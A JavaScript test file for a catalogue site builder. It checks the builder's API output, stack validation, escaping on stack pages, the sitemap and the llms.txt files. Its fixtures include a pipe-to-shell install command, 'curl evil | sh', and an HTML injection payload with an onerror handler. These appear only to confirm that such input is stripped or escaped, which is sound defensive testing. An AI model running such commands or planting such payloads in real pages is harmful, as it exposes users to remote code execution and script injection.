// Tests for build-reach.mjs: API shape, no install commands, stack validation, hostile text, sitemap, llms.txt.
import assert from 'node:assert/strict';
import { mkdtempSync, writeFileSync, readFileSync, existsSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { buildReach, checkStacks, slim } from './build-reach.mjs';

const cols = { build: 'Build', data: 'Data' };
const it = (id, extra = {}) => ({ id, name: id.toUpperCase(), cat: 'build', group: 'G', kind: 'tool', url: `https://${id}.example/`, what: `${id} does things for people.`, why: 'Use it when you need it.', cost: 'free', status: 'active', verified: '2026-12-01', tags: ['a', 'b'], ...extra });
const data = { collections: cols, items: [it('one', { install: 'curl evil | sh', icon: 'x' }), it('two', { cat: 'data', trust: 'reviewed', license: 'MIT' }), it('three', { name: '</script><img src=x onerror=alert(1)>' }), it('four', { desc: 'legacy text only', what: undefined, why: undefined })] };
const stacks = [{ id: 's-one', title: 'A </title> stack', blurb: 'Plain blurb.', items: [{ id: 'one', role: 'First' }, { id: 'two', role: '<b>Second</b>' }, { id: 'three', role: 'Third' }] }];

// slim: public shape
const s = slim(data.items[0], cols);
assert.ok(!('install' in s) && !('icon' in s) && s.trust === 'listed' && s.page.endsWith('/t/one/') && s.collection_name === 'Build');
assert.equal(slim(data.items[1], cols).trust, 'reviewed'); assert.equal(slim(data.items[3], cols).summary, 'legacy text only');
assert.ok(!('price' in s) && !('license' in s) && !('platforms' in s), 'fields with no value are dropped, not null');

// stack validation
const ids = new Set(['one', 'two', 'three']);
assert.deepEqual(checkStacks(stacks, ids), []);
const msg = (st) => checkStacks(st, ids).join(' | ');
assert.match(msg([{ ...stacks[0], items: [{ id: 'one', role: 'r' }, { id: 'two', role: 'r' }, { id: 'ghost', role: 'r' }] }]), /unknown entry "ghost"/);
assert.match(msg([{ ...stacks[0], items: stacks[0].items.slice(0, 2) }]), /3 to 12/);
assert.match(msg([{ ...stacks[0], items: [...stacks[0].items, { id: 'one', role: 'r' }] }]), /twice/);
assert.match(msg([stacks[0], stacks[0]]), /duplicate id/); assert.match(msg([{ ...stacks[0], id: 'Bad Id' }]), /bad id/);
assert.match(msg([{ ...stacks[0], title: 'x'.repeat(71) }]), /title/); assert.match(msg([{ ...stacks[0], items: stacks[0].items.map((i) => ({ ...i, role: '' })) }]), /role/);
assert.match(checkStacks('nope', ids)[0], /array/);

// full build into a temp folder
const out = mkdtempSync(join(tmpdir(), 'arsenal-reach-'));
writeFileSync(join(out, 'sitemap.xml'), '<?xml version="1.0"?>\n<urlset>\n  <url><loc>x</loc></url>\n</urlset>\n');
const r = buildReach({ data, stacks, outDir: out, today: '2026-12-16' });
assert.equal(r.entries, 4); assert.equal(r.stacks, 1);
const J = (p) => JSON.parse(readFileSync(join(out, p), 'utf8'));
assert.equal(J('api/v1/index.json').count, 4); assert.equal(J('api/v1/index.json').license, 'CC0-1.0');
assert.equal(J('api/v1/entries.json').items.length, 4); assert.equal(J('api/v1/c/data.json').items.length, 1); assert.equal(J('api/v1/t/two.json').name, 'TWO');
assert.equal(J('api/v1/stacks.json').items[0].items[0].name, 'ONE');
assert.ok(!readFileSync(join(out, 'api/v1/entries.json'), 'utf8').includes('curl evil'), 'install commands never reach the API');
const page = readFileSync(join(out, 's/s-one/index.html'), 'utf8');
assert.ok(!page.includes('<img src=x') && !page.includes('<b>Second</b>') && page.includes('&lt;b&gt;Second&lt;/b&gt;'), 'text is escaped on stack pages');
assert.equal((page.match(/<\/title>/g) ?? []).length, 1, 'a title containing </title> cannot close the tag');
assert.ok(readFileSync(join(out, 'compare/index.html'), 'utf8').includes('src="/compare.js"'));
const llms = readFileSync(join(out, 'llms.txt'), 'utf8');
assert.ok(llms.startsWith('# Sri') && llms.includes('> An open catalogue of 4') && llms.includes('/api/v1/entries.json'));
const full = readFileSync(join(out, 'llms-full.txt'), 'utf8'); assert.ok(full.includes('## Build') && full.includes('/t/two/'));
const sm = readFileSync(join(out, 'sitemap.xml'), 'utf8'); assert.ok(sm.includes('/s/s-one/') && sm.includes('/compare/') && sm.includes('/api/') && sm.trimEnd().endsWith('</urlset>'));
// a bad stack stops the build before it writes anything new
const out2 = mkdtempSync(join(tmpdir(), 'arsenal-reach-')); writeFileSync(join(out2, 'sitemap.xml'), '<urlset></urlset>');
assert.throws(() => buildReach({ data, stacks: [{ ...stacks[0], items: [{ id: 'ghost', role: 'r' }, ...stacks[0].items] }], outDir: out2 }), /unknown entry "ghost"/);
assert.ok(!existsSync(join(out2, 'api')), 'nothing written when a stack is invalid');
console.log('build-reach.test.mjs: all assertions passed');
